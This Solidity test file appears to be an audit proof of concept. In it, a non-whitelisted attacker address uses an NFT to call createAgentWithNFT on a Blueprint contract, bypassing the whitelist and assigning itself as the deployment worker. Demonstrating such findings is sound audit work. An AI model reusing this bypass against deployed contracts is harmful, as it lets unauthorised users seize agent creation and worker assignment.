// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_485_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address attacker = address(0xB0B);
        uint256 tokenId = 1;
        nft.mint(attacker, tokenId);

        _attacker(attacker);
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker unexpectedly whitelisted");

        bytes32 pid = keccak256("bypass-nft-worker-project");
        string memory proposal = "base64Proposal";
        string memory url = "https://example.com";
        address chosenWorker = attacker;

        bytes memory data = abi.encodeWithSelector(
            BlueprintCore.createAgentWithNFT.selector,
            pid,
            proposal,
            chosenWorker,
            url,
            tokenId
        );

        vm.startPrank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        vm.stopPrank();

        assertTrue(ok, "bypass failed");
        assertEq(uint256(uint8(blueprint.nftTokenIdMap(tokenId))), 2, "agent not created");

        bytes32 reqId = blueprint.getLatestDeploymentRequestID(attacker);
        assertTrue(reqId != bytes32(0), "no deployment request");
        (, address deployWorker) = blueprint.requestDeploymentStatus(reqId);
        assertEq(deployWorker, chosenWorker, "arbitrary worker not assigned");
    }
}
